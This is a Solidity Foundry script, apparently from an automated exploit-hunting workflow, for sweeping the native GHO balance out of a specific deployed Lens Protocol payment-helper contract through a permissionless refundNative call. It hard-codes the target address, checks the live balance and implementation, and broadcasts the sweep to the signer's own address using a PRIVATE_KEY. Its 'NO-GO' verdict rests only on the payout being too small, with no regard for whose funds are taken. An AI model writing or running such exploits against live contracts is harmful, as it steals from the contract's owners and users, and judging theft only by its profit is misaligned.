// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

/// Minimal no-dependency cheatcode interface (no forge-std vendored).
interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function load(address target, bytes32 slot) external view returns (bytes32);
}

interface ILensNativePaymentHelper {
    function refundNative(address to) external;
}

/// EX-336 — Lens Protocol LensNativePaymentHelper permissionless native GHO sweep.
///
/// VERDICT: NO-GO (category no_go). The authorization flaw is LIVE and fork-proven at
/// Lens Chain block 6621689 (2026-12-30T03:04:05Z): any caller can call
/// refundNative(payout) and sweep the helper's whole native GHO balance of 0.03 GHO
/// (=$0.02996 at live GHO $0.998814) to an existing payout account. Gas is ~194,202
/// units at 2.7712 gwei = 0.000538 GHO (~$0.00054), leaving ~$0.02943 on Lens Chain.
/// Far below the $5 floor; balance does not accrue (constant 0.03 GHO since at least
/// block 6586860) and ETH<->Lens bridging costs exceed the gross.
///
/// NOTE: Lens Chain is a ZKsync zkEVM chain. Plain Foundry/revm cannot execute its
/// zkEVM bytecode correctly, so preflight/dry-run simulation is performed RPC-side by
/// run.sh (`cast call` / `eth_estimateGas`, documented in evidence/) and this script is
/// intended for guarded broadcast with `--skip-simulation` after that preflight, or with
/// foundry-zksync. It reads PRIVATE_KEY from env, derives the payout (signer EOA),
/// verifies the pinned implementation/balance live, then calls refundNative(payout).
contract EX336LensSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant HELPER = 0x1cCf0A481e3824E271C4b89a79E00c838D4A465B;
    address constant EXPECTED_IMPL = 0xf14155b9F77E2302A8a849038B94891F98909C7b;
    // keccak256("eip1967.proxy.implementation") - 1
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    uint256 constant EXPECTED_BALANCE = 30_000_000_000_000_000; // 0.03 GHO at pin 6621689

    event SweepRun(
        address indexed actor,
        address indexed payout,
        uint256 helperBalanceBefore,
        uint256 helperBalanceAfter
    );

    receive() external payable {}

    function run() external {
        // RPC_URL is supplied via --rpc-url by run.sh; read here only to enforce presence.
        require(bytes(vm.envString("RPC_URL")).length > 0, "RPC_URL env required");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "PRIVATE_KEY env required");
        address actor = vm.addr(pk);
        _preflight();
        require(actor.balance > 0, "ABORT: signer has no native GHO for gas");
        uint256 beforeBal = HELPER.balance;
        vm.startBroadcast(pk);
        ILensNativePaymentHelper(HELPER).refundNative(actor);
        vm.stopBroadcast();
        emit SweepRun(actor, actor, beforeBal, HELPER.balance);
    }

    function _preflight() internal view {
        require(HELPER.code.length > 0, "ABORT: helper has no code on this chain");
        require(HELPER.balance == EXPECTED_BALANCE, "ABORT: helper balance changed; re-derive economics");
        bytes32 impl = vm.load(HELPER, IMPL_SLOT);
        require(address(uint160(uint256(impl))) == EXPECTED_IMPL, "ABORT: implementation upgraded/changed");
    }
}
